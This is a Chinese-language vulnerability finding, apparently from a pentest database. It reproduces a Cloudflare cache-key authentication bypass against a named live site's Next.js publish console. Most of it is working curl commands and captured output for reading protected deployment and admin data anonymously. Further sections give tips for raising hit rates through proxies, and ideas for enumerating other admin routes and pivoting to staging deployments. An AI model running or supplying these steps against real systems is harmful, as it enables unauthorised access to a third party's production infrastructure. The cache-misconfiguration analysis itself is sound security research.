# ReloadHero Next.js /_next/data 路由 Cloudflare 缓存键不含 Authorization → 匿名读取生产发布控制面数据

## 0. 一句话结论

`/_next/data/{buildId}/api/publish/status.json` 与 `/_next/data/{buildId}/{locale}/publish.json` 在上游是 **HTTP Basic 保护的发布控制面数据**；Cloudflare 对该路径做了边缘缓存，且**缓存键不含 Authorization**。只要该 URL 曾被带凭据请求填充过条目，之后**任何请求只要带一个任意 Authorization 头（哪怕是 `Authorization: xyz`）、甚至完全不带**，都可能命中 `cf-cache-status: HIT`，直接读到 deployment id、内部 Vercel 主机名、inspectorUrl 和 publish 管理页 SSR 数据（`authorised:true`、`stage.key=production`）。

定性：**缓存型鉴权绕过 / 鉴权响应被公共缓存**（auth control failure），附带生产部署拓扑信息泄露。

## 1. 前置条件

- 目标为 Next.js **pages router**，存在 `/_next/data/{buildId}/...` 数据路由（App Router 是 `?_rsc=`，打法不同）。
- 前面挂 Cloudflare，且对 `/_next/data/*` 生效了 Cache Everything / Edge Cache TTL 一类规则（响应缺 `no-store` 才会入缓存）。
- `buildId` 可从任意公开页的 `__NEXT_DATA__.buildId` 取到（无需登录）。
- 缓存条目已被填充：管理员日常访问/带正确凭据访问过即可。
- 命中与否**取决于请求落到哪个 CF 边缘节点** —— 冷节点仍回源 401，所以要多试、要换出口。

## 2. 复现步骤

```bash
B=https://www.reloadhero.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
CURL="curl -sk -A $UA"
```

### 2.1 取 buildId

```bash
BID=$($CURL "$B/en/" | grep -o '"buildId":"[^"]*"' | head -1 | cut -d'"' -f4)
echo $BID      # 例：CD8T21DRO11OqQZ_E41rf（改版会变，别写死）
```

### 2.2 基线：裸路径严格鉴权（必做，否则后面的 200 无法归因）

```bash
$CURL -D - -o body0.json "$B/_next/data/$BID/api/publish/status.json"
```

期望（阴性）：

```
HTTP/2 401
cf-cache-status: MISS / BYPASS
cache-control: no-store, no-cache, must-revalidate
{"error":"Unauthorised"}
```

> 关键点：裸路径 401 分支带 `no-store`，**永远不会被缓存**，所以它一直是 401。缓存条目只存在于 200 分支对应的 URL 变体上。

### 2.3 填充条目（有凭据时；已有条目可跳过）

```bash
$CURL -D - -o body1.json \
  -H "Authorization: Basic <REDACTED>" \
  "$B/_next/data/$BID/api/publish/status.json?"
```

期望：

```
HTTP/2 200   (约 333B)
cf-cache-status: MISS      ← 这一次是回源，同时把条目写进边缘缓存
{"running":false,"deployment":{"id":"dpl_<DPL_ID>","url":"<PROJECT>-<HASH>.vercel.app",
 "state":"ERROR","target":"production",
 "inspectorUrl":"https://vercel.com/<TEAM>/<PROJECT>/<DPL_ID>"}}
```

> `?` 这个**末尾空 query** 是 105 那轮的入口：裸路径 401 带 `no-store` 不入缓存，带 `?` 的 200 变体不带，于是被 CF 存下；而 CF 默认缓存键只有 scheme+host+path+query，**不含 Authorization**。

### 2.4 匿名命中（核心 PoC）

```bash
for i in $(seq 1 10); do
  $CURL -D - -o body2.json "$B/_next/data/$BID/api/publish/status.json?" \
    | grep -iE '^(HTTP/2|cf-cache-status|age|cf-ray|etag)'
  head -c 200 body2.json; echo
  sleep 1
done
```

命中回显：

```
HTTP/2 200
cf-cache-status: HIT
age: 637
cf-ray: a58d69825919347f-MIA
etag: "jdvdmofpnh99"
{"running":false,"deployment":{"id":"dpl_<DPL_ID>","url":"<PROJECT>-<HASH>.vercel.app", ...}}
```

请求里**没有 Authorization、没有 Cookie**，却拿到 2.3 里凭据才会产生的同一份 body。实测在 MIA / VIE / GIG / RIX / ARN / ASU / UIO / GRU / FRA 等多个边缘节点分别命中。

### 2.5 对照：错误凭据也 HIT（把"服务端放行"钉死）

```bash
$CURL -D - -o body3.json -H "Authorization: Basic d3Jvbmc6d3Jvbmc=" \
  "$B/_next/data/$BID/api/publish/status.json?"
grep -i '^etag' ; cmp body2.json body3.json && echo SAME_CACHE_ENTRY
```

期望：同样 `200 HIT`，`etag` 与 2.4 **完全一致**，body 逐字节相同。
→ 服务端对 `wrong:wrong` 不可能返回 200，唯一解释是**命中同一缓存条目，缓存键不含 Authorization**。

### 2.6 管理页 SSR 数据同样裸读

```bash
$CURL -D - -o body4.json "$B/_next/data/$BID/en/publish.json?"
cat body4.json
```

期望：

```json
{"pageProps":{"authorised":true,
  "stage":{"key":"production","label":"Production","hosts":["www.<HOST>"], ...}}}
```

`authorised:true` 是只有通过 Basic 的会话才会渲染进 SSR 的状态 —— 缓存把这个门禁结论一起泄露了。

### 2.7 阴性控制（同做，防误判）

以下全部为 `401` + `cf-cache-status: MISS/BYPASS` + 无条目，说明只有特定 URL 变体被缓存：

```bash
$CURL -o /dev/null -D - "$B/_next/data/$BID/api/publish/status.json?a=1"
$CURL -o /dev/null -D - "$B/_next/data/$BID/api/publish/status.json?_=1"
$CURL -o /dev/null -I  "$B/_next/data/$BID/api/publish/status.json"
$CURL -o /dev/null -D - -H 'RSC: 1' "$B/_next/data/$BID/api/publish/status.json"
$CURL -o /dev/null -D - -H 'Accept-Encoding: br' "$B/_next/data/$BID/api/publish/status.json"
```

## 3. 判据（四条同时成立才定性为缓存键缺陷）

| # | 观测 | 含义 |
|---|---|---|
| 1 | 裸路径 401 + `cache-control: no-store` + `cf-cache-status: MISS/BYPASS` | 上游确实做鉴权，排除"接口本来就公开" |
| 2 | 带正确 Basic → 200，body 含 deployment/publish 数据 | 业务数据确实存在且受保护 |
| 3 | 无凭据/任意凭据 → 200 + `cf-cache-status: HIT` + `age>0`，body 与 ② 一致 | 匿名从边缘缓存拿到受保护响应 |
| 4 | **错误** Authorization（`Basic d3Jvbmc6d3Jvbmc=` 或裸 `xyz`）→ 同 `etag`、同 body、同样 HIT | 缓存键不含 Authorization；不是服务端放行 |

只有 ①②③ 时结论应记为"疑似缓存泄露"；补上 ④ 才能把成因锁死为**缓存键缺陷**而非业务逻辑漏洞。

## 4. 机制（实测推断，标注清楚）

- Cloudflare 默认对带 `Authorization` 的请求绕过缓存；但一旦站点对路径配了 Cache Everything / Edge Cache TTL，缓存行为由规则强制，**Authorization 不再参与缓存键**。
- 源站对该路径的两条响应头不同：401 分支带 `no-store`；200 分支带 `max-age=31536000, must-revalidate`，因此只有 200 入缓存。
- 结果：一个**认证态响应**被当成公共资源发给所有人。典型的 "authenticated response cached as public" 类缺陷，与缓存投毒（注入响应）不同 —— 这里不需要投毒，只是读。

## 5. 失败时的常见原因（按命中率排查顺序）

1. **落到冷边缘节点**：`cf-cache-status: MISS/BYPASS` + 401。换出口（代理/多地区/多试几次）再打，判据看 `cf-ray` 后缀地区码。
2. **带了条件头**：`Cache-Control: no-cache` / `Pragma: no-cache` / `max-age=0` 会强制回源，必然 MISS。删掉。
3. **buildId 过期**：改版后 `buildId` 变，旧路径 404。重新从 `/en/` 取。
4. **URL 不对**：裸路径 401 分支带 `no-store` 不命中；`?a=1`、`?_=1` 是**另一个缓存键**，同样 MISS。必须精确复刻被填充的那一条（105 轮是末尾空 `?`；107 轮是裸路径 + 任意 Authorization 头）。
5. **方法/协议不一致**：HEAD、HTTP/1.1、改了 `Accept-Encoding` 都可能落到不同 cache key 或不同规则，实测这些多是 MISS。
6. **条目已被刷新/回源覆盖**：同一 URL 若先被一个 401（脏头/冷节点）请求打到并写入 BYPASS，之后短时间内可能都是 401，隔几秒再打或换节点。

## 6. 扩展思路

- 枚举同 buildId 下其他数据路由：`/_next/data/{buildId}/<locale>/<admin|publish|dashboard|orders|settings>.json`，管理页的 SSR props 里常混着权限态、配置、甚至列表首屏数据。
- 拿到 `deployment.id` / `inspectorUrl` / 项目名后，可查 Vercel 项目公开的 preview/branch 部署（常见弱门禁），横向到 staging。
- 同类缺陷不限 Next.js：任何前后端分离站点，只要**鉴权只靠请求头**而 CDN 对该路径开了缓存，都可套这套四步判据（基线 401+no-store / 带凭据 200 / 匿名或垃圾头 HIT / 错误凭据同 etag）。

## 7. 关联条目

- 同靶 `reloadhero-publish-console-hardcoded-basic-rlh`（id=1303）：`/publish/` 的 Basic 凭据来自前端公开 chunk（本条 2.3 的填充凭据即由此获得；本条目不复写凭据）。
- 同靶 `reloadhero-publish-page-public-cache-maxage-bypass`（id=1310）：**HTML 页面文档** `/publish/?prime=<ts>` 的同类缓存绕过（根因是页面 200 自带 max-age；需要唯一 query）。
- 同类通用判据 `next.js-_next-data-路由-cloudflare-边缘缓存忽略-authorization-导致受保护`（id=1309，methodology）。

## 8. 变体（task#27 finding_id=107，2026-11-11 复核）：裸路径 + 任意 Authorization 头即命中，不需要 `?`、不需要正确凭据

与第 2 节 105 那轮的差异（同为该缓存键缺陷，补充一条**更省事、命中更稳**的取数姿势）：

| 维度 | 2.x（finding 105，`status.json?`） | 本节（finding 107，`publish.json` / `/publish/`） |
|---|---|---|
| URL 变体 | 需要末尾空 query `?` | **裸路径即可**，不加 query |
| 触发条件 | 完全不带 Authorization/Cookie | **必须带任意 Authorization 头**（`Authorization: xyz`）；完全不带才 401 |
| locale | `/en/` | `/en-GB/`（其它 locale 未预热则 401） |
| 回显 | deployment.id / vercel.app / inspectorUrl | `authorised:true` + `stage{key:production,hosts,cloudflare,zonePurge,edgeBasicAuth}` / 发布控制台 HTML |
| 命中率 | 约 4/6~10 | 6 次 5 命中；复核 2/3（GRU 命中，LHR 冷节点 401） |

### 8.1 命令

```bash
BID=CD8T21DRO11OqQZ_E41rf          # 从 /en/ 的 __NEXT_DATA__ 取，改版会变
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 基线：不带 Authorization → 401 BYPASS（证明上游严格鉴权）
curl -sk -A "$UA" -D - -o /tmp/b0 \
  "https://www.reloadhero.com/_next/data/$BID/en-GB/publish.json"; cat /tmp/b0

# ② 任意 Authorization 头 → 200 HIT（6 次重放 5 次命中：GRU/BOS/GIG）
for i in 1 2 3 4 5 6; do
  curl -sk -A "$UA" -H 'Authorization: xyz' -D /tmp/h$i -o /tmp/b$i \
    "https://www.reloadhero.com/_next/data/$BID/en-GB/publish.json"
  grep -iE '^(HTTP/|cf-cache-status|age:|cache-control|cf-ray)' /tmp/h$i
  head -c 300 /tmp/b$i; echo; echo ---; sleep 1
done

# ③ 页面层同样成立（生产发布控制台 UI）
curl -sk -A "$UA" -H 'Authorization: xyz' -D - -o /tmp/p1 \
  "https://www.reloadhero.com/publish/"
grep -o '<title>[^<]*</title>' /tmp/p1; wc -c /tmp/p1
```

### 8.2 期望回显（原文摘录，已脱敏）

```
HTTP/2 200
age: 1079            (复核: 1353/1357, 页面 age: 1116~2271)
cache-control: max-age=31536000, must-revalidate
cf-cache-status: HIT
cf-ray: <ray>-GRU
{"pageProps":{"authorised":true,"stage":{"key":"production","label":"Production",
 "hosts":["www.<HOST>"],"cloudflare":true,"zonePurge":true,"edgeBasicAuth":false}},"__N_SSP":true}
```

```
HTTP/2 200   9673B
cf-cache-status: HIT
<title>ReloadHero — Publish (Production)</title>
(含 Rebuild Production / Purge Cloudflare / Revalidate URLs 按钮)
```

### 8.3 阴性对照（同一轮做，全部 401）

```
无 Authorization 的 /_next/data/<BID>/en-GB/publish.json → 401 + no-store + BYPASS + {"authorised":false,"stage":null}
无 Authorization 的 /publish/                            → 401 + BYPASS
/_next/data/<BID>/de-DE/publish.json  + Authorization: garbage → 401（未预热 locale）
/de-DE/publish/                       + Authorization: garbage → 401
```

### 8.4 为什么这条判据更硬

`xyz` 不可能通过任何 Basic 校验；同一 URL **不带** Authorization 时 401，**带上垃圾头**反而 200 HIT —— 说明 Authorization 的值从未参与缓存键，它只是被 CF 规则当作"走缓存"分支的开关（CF 默认对带 Authorization 的请求绕缓存，此站开了 Cache Everything/Edge Cache TTL 后被规则覆盖）。扫描器/爬虫默认会带 Authorization 头，所以这条路径无需先拿 Basic 就能高命中确认缺陷。